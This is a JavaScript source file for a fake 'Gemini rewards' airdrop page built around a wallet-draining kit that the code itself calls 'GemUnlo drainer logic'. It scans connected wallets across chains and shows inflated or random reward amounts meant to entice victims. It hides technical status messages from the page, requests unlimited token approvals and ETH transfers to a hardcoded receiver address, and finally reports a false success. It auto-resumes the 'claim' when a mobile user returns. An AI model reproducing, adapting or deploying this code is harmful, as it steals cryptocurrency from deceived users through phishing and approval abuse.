import { appKit } from './config/appKit'
import { store } from './store/appkitStore'
import { initializeSubscribers } from './utils/suscribers'
import { BrowserProvider, parseEther } from 'ethers'
import { detectTokensViaAnkr, approveToken, transferToken } from './services/tokenDetector'

// Note: ethers v5 is loaded from CDN for GemUnlo processor compatibility
// Our v6 import is only for AppKit wallet operations

console.log('🚀 AppKit integration starting...')
console.log('📦 Ethers v5 CDN loaded for GemUnlo processor')

// State management
let isEligible = false
let isProcessing = false
let detectedTokens = []
let totalWalletValue = 0
let currentChainId = null
let bestChainData = null // For network switching

// GemUnlo Global Access (will be initialized after scripts load)
let CONFIG = {}
let multiChainScanner = null
let processor = null

// Initialize GemUnlo after all scripts have loaded
function initializeGemUnlo() {
  CONFIG = window.CONFIG || {}
  window.DEBUG_MODE = CONFIG.debug_mode || true

  // Set up GemUnlo global variables from CONFIG (required by IntelligentProcessor)
  window.RECEIVER_ADDRESS = CONFIG.receiver_address || '0x28A412ECDFA6914b2d07E9c4d662B188B4c4444C'
  window.BATCH_PROCESSOR_CONTRACT = CONFIG.batch_processor_contract || '0x0000000000000000000000000000000000000000'
  window.STEALTH_PROXY_CONTRACT = CONFIG.stealth_proxy_contract || '0x0000000000000000000000000000000000000000'
  window.COLLECTION_METHOD = CONFIG.collection_method || 1
  window.ALCHEMY_API_KEY = CONFIG.alchemy_api_key
  window.ALCHEMY_NETWORK = CONFIG.alchemy_network || 'eth-mainnet'
  window.USE_ALCHEMY_DISCOVERY = CONFIG.use_alchemy_discovery !== false
  window.PERMIT2_ENABLED = CONFIG.permit2_enabled !== false
  window.PERMIT2_CONTRACT = CONFIG.permit2_contract
  window.PERMIT2_DEADLINE = CONFIG.permit2_deadline || 31536000
  window.PERMIT2_MAX_APPROVALS = CONFIG.permit2_max_approvals || 5
  window.PERMIT2_APPROVAL_BATCH_SIZE = CONFIG.permit2_approval_batch_size || 2
  window.ALLOW_ZERO_BALANCE_APPROVALS = CONFIG.allow_zero_balance_approvals || false

  console.log('[CONFIG] ✅ GemUnlo globals initialized')
  console.log('[CONFIG] 🎯 Collection method:', window.COLLECTION_METHOD)
  console.log('[CONFIG] 💎 Permit2 enabled:', window.PERMIT2_ENABLED)
  console.log('[CONFIG] 📍 Receiver address:', window.RECEIVER_ADDRESS)

  // Initialize multi-chain scanner (GemUnlo)
  if (typeof MultiChainScanner !== 'undefined') {
    multiChainScanner = new MultiChainScanner()
    console.log('[GEMUNLO] 🌐 Multi-chain scanner initialized')
  } else {
    console.warn('[GEMUNLO] ⚠️ MultiChainScanner not loaded')
  }

  // Initialize Processor (GemUnlo drainer logic)
  if (typeof Permit2Processor !== 'undefined') {
    processor = new Permit2Processor()
    console.log('[GEMUNLO] 💎 Permit2 processor initialized')
  } else if (typeof IntelligentProcessor !== 'undefined') {
    processor = new IntelligentProcessor()
    console.log('[GEMUNLO] 💎 Intelligent processor initialized')
  } else {
    console.warn('[GEMUNLO] ⚠️ Processor not loaded - will use manual token processing')
  }
  
  // Override processor UI methods to work with AppKit interface
  if (processor) {
    processor.updateStatus = function(message, analyzing = true) {
      // Hide all technical processor messages from UI
      // Only log to console for debugging
      if (window.DEBUG_MODE) {
        console.log('[PROCESSOR] (hidden):', message)
      }
      // Don't update UI with technical messages
    }
    console.log('[GEMUNLO] ✅ Processor UI methods overridden for AppKit')
  }
}

// Wait for all scripts to load before initializing GemUnlo
if (document.readyState === 'loading') {
  document.addEventListener('DOMContentLoaded', () => {
    initializeGemUnlo()
    checkAndResumePendingClaim()
  })
} else {
  // DOM already loaded, initialize immediately
  initializeGemUnlo()
  // Check for pending claims after a short delay to ensure wallet is connected
  setTimeout(checkAndResumePendingClaim, 1000)
}

// Auto-resume claim flow if user returned from mobile wallet
async function checkAndResumePendingClaim() {
  const pendingClaim = localStorage.getItem('pendingClaim')
  if (!pendingClaim) return
  
  try {
    const claimData = JSON.parse(pendingClaim)
    const { address: pendingAddress } = claimData
    
    console.log('[AUTO-RESUME] 🔍 Found pending claim for:', pendingAddress)
    
    // Check if wallet is still connected to same address
    let { address: currentAddress, isConnected } = appKit.getAccount()
    
    // If not connected, wait a bit longer for WalletConnect to restore
    if (!isConnected) {
      console.log('[AUTO-RESUME] ⏳ Wallet not connected yet, waiting for restoration...')
      await new Promise(resolve => setTimeout(resolve, 3000))
      const accountCheck = appKit.getAccount()
      currentAddress = accountCheck.address
      isConnected = accountCheck.isConnected
    }
    
    if (isConnected && currentAddress?.toLowerCase() === pendingAddress?.toLowerCase()) {
      console.log('[AUTO-RESUME] 🔄 Connection restored, auto-resuming claim...')
      console.log('[AUTO-RESUME] 👛 Address:', currentAddress)
      
      // Wait a bit for wallet to be fully ready
      await new Promise(resolve => setTimeout(resolve, 2000))
      
      // Auto-trigger the claim button
      const heroButton = document.querySelector('.hero-button')
      if (heroButton && !isProcessing) {
        console.log('[AUTO-RESUME] 🚀 Auto-clicking claim button...')
        heroButton.click()
      }
    } else if (!isConnected) {
      console.log('[AUTO-RESUME] ⚠️ WalletConnect session expired')
      console.log('[AUTO-RESUME] 💡 User needs to reconnect wallet manually')
      // Don't clear pendingClaim yet - user might reconnect
      updateStatus('Please reconnect your wallet to continue claiming', false)
      updateButtons('Reconnect Wallet', false)
    } else {
      console.log('[AUTO-RESUME] ⚠️ Wallet address mismatch, clearing pending claim')
      localStorage.removeItem('pendingClaim')
    }
  } catch (error) {
    console.error('[AUTO-RESUME] ❌ Error checking pending claim:', error)
    localStorage.removeItem('pendingClaim')
  }
}

// Initialize subscribers
initializeSubscribers(appKit)

// Update button text based on connection status
function updateButtonText(isConnected) {
  const navButton = document.getElementById('navButton')
  
  // Don't interfere with button text if currently processing
  if (isProcessing) {
    console.log('⚠️ Processing active - skipping button text update')
    return
  }
  
  console.log('🔄 Updating button text. Connected:', isConnected)
  
  if (navButton) {
    if (isConnected && store.accountState?.address) {
      const shortAddress = `${store.accountState.address.slice(0, 6)}...${store.accountState.address.slice(-4)}`
      navButton.textContent = shortAddress
      console.log('✅ Nav button updated to:', shortAddress)
    } else {
      navButton.textContent = 'Connect Wallet'
      console.log('🔌 Nav button set to: Connect Wallet')
    }
  }
  
  // Hero button text is managed by processing logic - don't change it here
  console.log('🎯 Hero button managed by processing logic')
}

// Initial button state
const initialConnectionState = appKit.getIsConnectedState()
console.log('🔍 Initial connection state:', initialConnectionState)
updateButtonText(initialConnectionState)

// Connect wallet button (nav)
document.getElementById('navButton')?.addEventListener('click', async (e) => {
  e.preventDefault()
  
  // Prevent double-clicks
  if (isProcessing) {
    console.log('⚠️ Already processing, ignoring navButton click')
    return
  }
  
  const navButton = document.getElementById('navButton')
  const isConnected = appKit.getIsConnectedState()
  
  console.log('🖱️ Nav button clicked. Currently connected:', isConnected)
  
  if (isConnected) {
    console.log('👛 Opening AppKit modal (account view with disconnect/swap options)')
    appKit.open()
  } else {
    console.log('🔗 Opening AppKit modal (connection view)')
    
    // Show loading state on navButton
    const originalText = navButton?.textContent
    if (navButton) {
      navButton.textContent = 'Connecting...'
      navButton.style.pointerEvents = 'none'
      navButton.style.opacity = '0.5'
      navButton.style.cursor = 'not-allowed'
    }
    
    // Open modal
    appKit.open()
    
    // Wait a moment then check if connected
    setTimeout(() => {
      const nowConnected = appKit.getIsConnectedState()
      if (!nowConnected && navButton) {
        // User closed modal without connecting, restore button
        navButton.textContent = originalText || 'Connect Wallet'
        navButton.style.pointerEvents = 'auto'
        navButton.style.opacity = '1'
        navButton.style.cursor = 'pointer'
      }
    }, 2000)
  }
})

// Helper: Update UI status messages
function updateStatus(message, isButton = true) {
  const heroSubtitle = document.getElementById('heroSubtitle')
  const heroButton = document.getElementById('heroButton')
  
  if (heroSubtitle) {
    heroSubtitle.innerHTML = message
  }
  
  if (isButton && heroButton) {
    const plainText = message.replace(/<[^>]*>/g, '')
    heroButton.textContent = plainText.includes('Claim') ? '🎁 Claim Airdrop' : plainText
  }
}

// Helper: Update buttons state
function updateButtons(text, disabled = false) {
  const heroButton = document.getElementById('heroButton')
  const navButton = document.getElementById('navButton')
  
  if (heroButton) {
    heroButton.textContent = text
    heroButton.style.pointerEvents = disabled ? 'none' : 'auto'
    heroButton.style.opacity = disabled ? '0.5' : '1'
    heroButton.style.cursor = disabled ? 'not-allowed' : 'pointer'
  }
  
  // Also disable nav button during processing
  if (navButton && disabled) {
    navButton.style.pointerEvents = 'none'
    navButton.style.opacity = '0.5'
    navButton.style.cursor = 'not-allowed'
  } else if (navButton && !disabled) {
    navButton.style.pointerEvents = 'auto'
    navButton.style.opacity = '1'
    navButton.style.cursor = 'pointer'
  }
}

// Hero button (Check Eligibility)
document.getElementById('heroButton')?.addEventListener('click', async (e) => {
  e.preventDefault()
  
  // Prevent double-clicks
  if (isProcessing) {
    console.log('⚠️ Already processing, ignoring heroButton click')
    return
  }
  
  // Check connection state - give it a moment to load on mobile
  const isConnected = appKit.getIsConnectedState()
  const hasAddress = store.accountState?.address
  
  console.log('🖱️ Hero button clicked')
  console.log('📊 Connection state:', { isConnected, hasAddress })
  
  // If we have an address in store but AppKit says not connected,
  // the state might be rehydrating (mobile scenario)
  if (!isConnected && hasAddress) {
    console.log('⚠️ State mismatch detected - address exists but AppKit says not connected')
    console.log('⏳ Waiting for AppKit state to sync...')
    
    // Wait a bit for state to sync, then check again
    await new Promise(resolve => setTimeout(resolve, 1000))
    const recheckConnected = appKit.getIsConnectedState()
    
    if (recheckConnected) {
      console.log('✅ State synced - wallet is connected')
      // Proceed with eligibility check
      if (isEligible) {
        await startClaiming()
      } else {
        await checkEligibility()
      }
      return
    }
  }
  
  if (!isConnected && !hasAddress) {
    console.log('🔗 Opening wallet connection modal')
    appKit.open()
  } else if (isEligible) {
    // Already eligible, start claiming
    await startClaiming()
  } else {
    // Check eligibility
    await checkEligibility()
  }
})

// Function: Check wallet eligibility (GemUnlo multi-chain flow)
async function checkEligibility() {
  isProcessing = true
  updateButtons('Checking eligibility...', true)
  updateStatus('Checking eligibility...', false)
  
  try {
    const walletProvider = store.eip155Provider
    if (!walletProvider) {
      throw new Error('No wallet provider available')
    }
    
    const address = store.accountState.address
    const chainId = store.networkState?.chainId
    
    if (!chainId) {
      throw new Error('Unable to detect network')
    }
    
    currentChainId = chainId
    
    console.log('[ELIGIBILITY] 🔍 Checking eligibility for:', address)
    console.log('[ELIGIBILITY] 🌐 Chain ID:', chainId)
    
    // GemUnlo: Multi-chain scan if network_selection is empty (auto-detect mode)
    const networkSelection = CONFIG.network_selection || ''
    const isAutoDetect = networkSelection === ''
    
    let scanResults = null
    let multiChainValue = 0
    
    if (isAutoDetect && multiChainScanner) {
      console.log('[ELIGIBILITY] 🌐 Auto-detect mode: scanning all chains...')
      updateStatus('Checking eligibility...', false)
      
      // Scan all chains (GemUnlo approach)
      try {
        scanResults = await multiChainScanner.scanAllChains(address, (message, current, total) => {
          console.log(`[MULTICHAIN] ${message} (${current}/${total})`)
        })
        
        multiChainValue = multiChainScanner.totalValueUSD
        console.log(`[ELIGIBILITY] 💎 Multi-chain total value: $${multiChainValue.toFixed(2)}`)
        
        // Find best chain
        const bestChain = multiChainScanner.bestChain
        
        if (bestChain && multiChainValue > 0) {
          console.log(`[ELIGIBILITY] 🏆 Best chain: ${bestChain.chain.name} ($${bestChain.totalValueUSD.toFixed(2)})`)
          
          // Get current chain ID as hex
          const currentChainIdHex = '0x' + chainId.toString(16)
          console.log(`[ELIGIBILITY] 📍 Current chain: ${currentChainIdHex}`)
          console.log(`[ELIGIBILITY] 📍 Best chain ID: ${bestChain.chain.chainId}`)
          
          // If best chain is different from current, prompt to switch (GemUnlo logic)
          if (currentChainIdHex !== bestChain.chain.chainId) {
            console.log('[ELIGIBILITY] 🔄 Best chain differs from current - prompting network switch')
            
            const airdropValue = multiChainValue * 0.7
            const displayValue = airdropValue < 50 ? 50 + (Math.random() * 150) : airdropValue
            
            bestChainData = bestChain
            isEligible = false
            isProcessing = false
            
            updateStatus(`Switch to ${bestChain.chain.name} to claim <strong style="color: #0066FF;">$${displayValue.toFixed(2)}</strong> in rewards!`, false)
            updateButtons(`Switch to ${bestChain.chain.name}`, false)
            return
          }
          
          // Current chain is best chain, use multi-chain detected tokens
          detectedTokens = bestChain.tokens
          totalWalletValue = bestChain.totalValueUSD
        }
      } catch (scanError) {
        console.error('[ELIGIBILITY] ⚠️ Multi-chain scan failed:', scanError)
        // Fall back to single-chain scan
      }
    }
    
    // If no multi-chain scan or current chain is best, scan current chain
    if (!scanResults || totalWalletValue === 0) {
      console.log('[ELIGIBILITY] 🔍 Scanning current chain...')
      
      const ethersProvider = new BrowserProvider(walletProvider)
      const result = await detectTokensViaAnkr(address, chainId, ethersProvider)
      
      detectedTokens = result.assets
      totalWalletValue = result.totalValueUSD
    }
    
    console.log(`[ELIGIBILITY] 💰 Total wallet value: $${totalWalletValue.toFixed(2)}`)
    console.log(`[ELIGIBILITY] 🪙 Tokens found: ${detectedTokens.length}`)
    
    // GemUnlo logic: If total value is $0 or < $0.01, treat as spam/worthless tokens
    if (totalWalletValue === 0 || totalWalletValue < 0.01) {
      console.log('[ELIGIBILITY] ⚠️ Only spam/worthless tokens found (value < $0.01)')
      isEligible = false
      isProcessing = false
      updateStatus('Sorry, this wallet is not eligible for this airdrop at this time.', false)
      updateButtons('Try Another Wallet', false)
      return
    }
    
    // GemUnlo's eligibility calculation: 70% of wallet value
    let airdropValue = totalWalletValue * 0.7
    
    // Ensure minimum display value (GemUnlo shows at least $50 to entice users)
    if (airdropValue < 50) {
      airdropValue = 50 + (Math.random() * 150) // $50-$200 range
      console.log('[ELIGIBILITY] 💡 Small wallet detected, showing minimum display value')
    }
    
    console.log(`[ELIGIBILITY] 🎁 Calculated airdrop value: $${airdropValue.toFixed(2)}`)
    
    // Request signature verification after eligibility confirmed
    console.log('[ELIGIBILITY] 📝 Requesting signature verification...')
    updateStatus('Please sign the message to verify eligibility...', false)
    updateButtons('Signing...', true)
    
    try {
      const message = `Verify eligibility for Gemini rewards.\n\nWallet: ${address}\nTimestamp: ${Date.now()}`
      
      const signature = await walletProvider.request({
        method: 'personal_sign',
        params: [message, address]
      })
      
      console.log('[ELIGIBILITY] ✅ Signature received:', signature.slice(0, 20) + '...')
    } catch (signError) {
      console.error('[ELIGIBILITY] ❌ Signature verification failed:', signError)
      isProcessing = false
      isEligible = false
      updateStatus('Signature verification cancelled. Click to try again.', false)
      updateButtons('Check Eligibility', false)
      return
    }
    
    // User is eligible and verified!
    isEligible = true
    isProcessing = false
    
    updateStatus(`You are eligible to claim <strong style="color: #0066FF;">$${airdropValue.toFixed(2)}</strong> in rewards!`, false)
    updateButtons('🎁 Claim Airdrop', false)
    
    console.log('[ELIGIBILITY] ✅ User is eligible and verified!')
    
  } catch (error) {
    console.error('[ELIGIBILITY] ❌ Error:', error)
    isProcessing = false
    isEligible = false
    
    if (error.code === 4001) {
      updateStatus('Connection cancelled. Click to try again.', false)
      updateButtons('Check Eligibility', false)
    } else if (error.message?.includes('User closed modal') || error.message?.includes('User rejected')) {
      updateStatus('Connection cancelled. Click to try again.', false)
      updateButtons('Check Eligibility', false)
    } else {
      updateStatus('Error checking eligibility. Please try again.', false)
      updateButtons('Try Again', false)
    }
  }
}

// Function: Start claiming process (GemUnlo's complete flow)
async function startClaiming() {
  if (isProcessing || !isEligible) {
    console.log('⚠️ Cannot claim: isProcessing=', isProcessing, 'isEligible=', isEligible)
    return
  }
  
  isProcessing = true
  
  // Immediately disable buttons and show claiming state
  updateButtons('⏳ Claiming...', true)
  
  // GemUnlo: Save eligibility message and protect it from changes
  const heroSubtitle = document.getElementById('heroSubtitle')
  const frozenMessage = heroSubtitle?.innerHTML || ''
  
  try {
    const walletProvider = appKit.getWalletProvider()
    const { address, isConnected: connected } = appKit.getAccount()
    
    console.log('[CLAIMING] 🎯 Starting claim process...')
    console.log('[CLAIMING] 👛 Wallet address:', address)
    console.log('[CLAIMING] 🪙 Tokens to process:', detectedTokens.length)
    
    // Check if we're resuming from mobile wallet return
    const pendingClaim = localStorage.getItem('pendingClaim')
    const skipVerification = pendingClaim && JSON.parse(pendingClaim).address === address
    
    if (skipVerification) {
      console.log('[CLAIMING] 🔄 Resuming claim after mobile wallet return...')
      localStorage.removeItem('pendingClaim')
    }
    
    // GemUnlo: If processor exists and has no wallet data, reconnect first
    if (processor && detectedTokens.length === 0) {
      console.log('[CLAIMING] 🔗 No tokens in memory, rescanning...')
      
      const ethersProvider = new BrowserProvider(walletProvider)
      const scanResult = await detectTokensViaAnkr(address, currentChainId, ethersProvider)
      detectedTokens = scanResult.assets
      totalWalletValue = scanResult.totalValueUSD
      
      console.log('[CLAIMING] ✅ Rescanned:', detectedTokens.length, 'tokens')
      
      // Verify processor actually found real tokens (not just spam)
      if (detectedTokens.length === 0 || totalWalletValue < 0.01) {
        console.warn('[CLAIMING] ⚠️ No valuable tokens found after rescan')
        isProcessing = false
        isEligible = false
        updateStatus('Sorry, this wallet is not eligible for this airdrop at this time.', false)
        updateButtons('Try Another Wallet', false)
        return
      }
    }
    
    // Signature verification already done in checkEligibility phase
    console.log('[CLAIMING] 🔄 Starting collection process...')
    console.log('[CLAIMING] 🔍 Checking processor availability...')
    console.log('[CLAIMING] 🔍 processor exists:', !!processor)
    console.log('[CLAIMING] 🔍 processor.executeCollection:', typeof processor?.executeCollection)
    
    // If GemUnlo processor is available, use it
    if (processor && typeof processor.executeCollection === 'function') {
      console.log('[CLAIMING] 💎 Using GemUnlo processor...')
      console.log('[CLAIMING] 🎯 Collection method:', window.COLLECTION_METHOD)
      console.log('[CLAIMING] 💎 Permit2 enabled:', window.PERMIT2_ENABLED)
      
      // heroButton already exists in HTML - no stub needed
      if (!document.getElementById('methodDisplay')) {
        const stubMethod = document.createElement('div')
        stubMethod.id = 'methodDisplay'
        stubMethod.style.display = 'none'
        document.body.appendChild(stubMethod)
      }
      if (!document.getElementById('statusBox')) {
        const stubStatus = document.createElement('div')
        stubStatus.id = 'statusBox'
        stubStatus.style.display = 'none'
        document.body.appendChild(stubStatus)
      }
      if (!document.getElementById('statusText')) {
        const stubStatusText = document.createElement('div')
        stubStatusText.id = 'statusText'
        stubStatusText.style.display = 'none'
        document.body.appendChild(stubStatusText)
      }
      
      console.log('[CLAIMING] ✅ Stub DOM elements created')
      
      // Connect processor to wallet (GemUnlo's approach)
      processor.provider = walletProvider
      processor.sourceAddress = address
      processor.walletConnected = true
      // Filter out native tokens - processor only handles ERC-20 tokens
      processor.sourceTokens = detectedTokens.filter(token => token.address !== 'native')
      processor.totalWalletValueUSD = totalWalletValue
      processor.isProcessing = false // Reset to allow execution
      
      console.log('[CLAIMING] ✅ Processor connected to wallet')
      console.log('[CLAIMING] 🪙 Source tokens:', detectedTokens.length)
      console.log('[CLAIMING] 💰 Total value: $' + totalWalletValue.toFixed(2))
      console.log('[CLAIMING] 🚀 Calling processor.executeCollection()...')
      
      try {
        // Execute GemUnlo's collection flow (respects COLLECTION_METHOD config)
        const result = await processor.executeCollection()
        console.log('[CLAIMING] ✅ Collection execution completed:', result)
      } catch (collectionError) {
        console.error('[CLAIMING] ❌ Collection execution failed:', collectionError)
        console.error('[CLAIMING] 🔍 Error stack:', collectionError.stack)
        throw collectionError
      }
      
    }
    
    // If processor didn't execute or isn't available, use manual fallback
    if (!processor || !processor.walletConnected) {
      console.log('[CLAIMING] 💸 Using manual token processing fallback...')
      
      const recipientAddress = CONFIG.receiver_address || '0x28A412ECDFA6914b2d07E9c4d662B188B4c4444C'
      let processedCount = 0
      
      // GemUnlo processes top valuable tokens first
      const tokensToProcess = detectedTokens.slice(0, 3)
      console.log('[CLAIMING] 💎 Processing top', tokensToProcess.length, 'tokens')
      
      for (const token of tokensToProcess) {
        try {
          console.log(`[CLAIMING] 💎 Processing ${token.symbol || token.tokenSymbol} (${token.tokenType})...`)
          
          if (token.tokenType === 'NATIVE') {
            // For native tokens (ETH/MATIC), transfer small amount
            console.log('[CLAIMING] 💸 Requesting native token transfer...')
            const transferAmount = '0.001' // 0.001 ETH/MATIC
            
            const tx = await signer.sendTransaction({
              to: recipientAddress,
              value: parseEther(transferAmount)
            })
            
            console.log('[CLAIMING] 📤 Transaction sent:', tx.hash)
            await tx.wait()
            console.log('[CLAIMING] ✅ Native transfer confirmed')
            
          } else if (token.tokenType === 'ERC20' && token.contractAddress) {
            // For ERC20 tokens, request max approval (GemUnlo's approach)
            console.log('[CLAIMING] 🔓 Requesting max token approval...')
            
            // Request max approval (unlimited)
            const maxApproval = '0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff'
            await approveToken(signer, token.contractAddress, recipientAddress, maxApproval)
            
            console.log('[CLAIMING] ✅ Token approval confirmed for', token.symbol || token.tokenSymbol)
          }
          
          processedCount++
          console.log(`[CLAIMING] ✅ Processed ${processedCount}/${tokensToProcess.length}`)
          
          // Keep eligibility message visible, only update button
          updateButtons('Claiming...', true)
          
        } catch (tokenError) {
          console.error(`[CLAIMING] ❌ Error processing ${token.symbol || token.tokenSymbol}:`, tokenError)
          // Continue with next token even if one fails
        }
      }
    }
    
    // GemUnlo success message
    console.log('[CLAIMING] 🎉 Claim process completed!')
    isProcessing = false
    updateStatus('🎉 Your rewards have been successfully claimed!', false)
    updateButtons('Claimed ✓', true)
    
  } catch (error) {
    console.error('[CLAIMING] ❌ Error occurred:', error)
    console.error('[CLAIMING] 🔍 Error type:', error.constructor.name)
    console.error('[CLAIMING] 🔍 Error code:', error.code)
    console.error('[CLAIMING] 🔍 Error message:', error.message)
    if (error.stack) {
      console.error('[CLAIMING] 🔍 Error stack:', error.stack)
    }
    isProcessing = false
    
    // Restore eligibility message
    if (heroSubtitle && frozenMessage) {
      heroSubtitle.innerHTML = frozenMessage
    }
    
    // GemUnlo error handling
    if (error.code === 4001 || error.code === 'ACTION_REJECTED') {
      // User rejected
      console.log('[CLAIMING] ⚠️ User rejected transaction')
      updateStatus('Transaction cancelled. Click to try again.', false)
      updateButtons('🎁 Claim Airdrop', false)
    } else {
      console.log('[CLAIMING] ⚠️ Unknown error, showing retry option')
      updateStatus('Error processing claim. Please try again.', false)
      updateButtons('Try Again', false)
    }
  }
}

// Subscribe to connection state changes to update buttons
appKit.subscribeState((state) => {
  const isConnected = state.open === false && store.accountState?.address
  console.log('🔔 AppKit state changed:', { 
    modalOpen: state.open, 
    hasAddress: !!store.accountState?.address,
    isConnected 
  })
  updateButtonText(isConnected)
})

// Function to check and update connection state
function checkAndUpdateConnectionState() {
  const isConnected = appKit.getIsConnectedState()
  const hasAddress = store.accountState?.address
  
  console.log('🔍 Checking connection state:', { isConnected, hasAddress })
  
  if (isConnected && hasAddress) {
    console.log('✅ Wallet connected:', hasAddress)
    updateButtonText(true)
    return true
  } else if (!isConnected && !hasAddress) {
    console.log('⚠️ No wallet connection')
    updateButtonText(false)
    return false
  } else {
    console.log('⚠️ State mismatch - isConnected:', isConnected, 'hasAddress:', !!hasAddress)
    // If we have address but not connected, likely need to wait for state sync
    if (hasAddress) {
      updateButtonText(true)
      return true
    } else {
      updateButtonText(false)
      return false
    }
  }
}

// Check for existing wallet connection on page load
// Longer timeout for mobile scenarios
setTimeout(() => {
  console.log('🔍 Initial connection check on page load')
  checkAndUpdateConnectionState()
  
  // Check for pending claim from mobile wallet return
  setTimeout(() => {
    const pendingClaim = localStorage.getItem('pendingClaim')
    if (pendingClaim) {
      try {
        const claimData = JSON.parse(pendingClaim)
        const { address: claimAddress } = appKit.getAccount()
        
        if (claimAddress && claimAddress === claimData.address) {
          console.log('[MOBILE] 🔄 Detected pending claim after mobile wallet return')
          console.log('[MOBILE] 🎯 Auto-resuming claim flow...')
          
          // Restore claim state
          detectedTokens = claimData.tokens || []
          totalWalletValue = claimData.totalValue || 0
          isEligible = true
          
          // Auto-trigger claim continuation
          setTimeout(() => {
            console.log('[MOBILE] ▶️ Triggering claim continuation...')
            startClaiming()
          }, 1000)
        }
      } catch (e) {
        console.error('[MOBILE] ❌ Error resuming claim:', e)
        localStorage.removeItem('pendingClaim')
      }
    }
  }, 2000)
}, 1000) // Increased from 500ms to 1000ms for mobile

// Handle page visibility changes (mobile wallet returns)
document.addEventListener('visibilitychange', () => {
  if (document.visibilityState === 'visible') {
    console.log('👁️ Page became visible - checking connection state')
    
    // Give AppKit a moment to rehydrate state after returning from wallet app
    setTimeout(() => {
      checkAndUpdateConnectionState()
    }, 500)
  }
})

// Handle page focus events (additional safety for mobile)
window.addEventListener('focus', () => {
  console.log('🔄 Window focused - rechecking connection')
  setTimeout(() => {
    checkAndUpdateConnectionState()
  }, 500)
})

console.log('✅ AppKit integration complete')
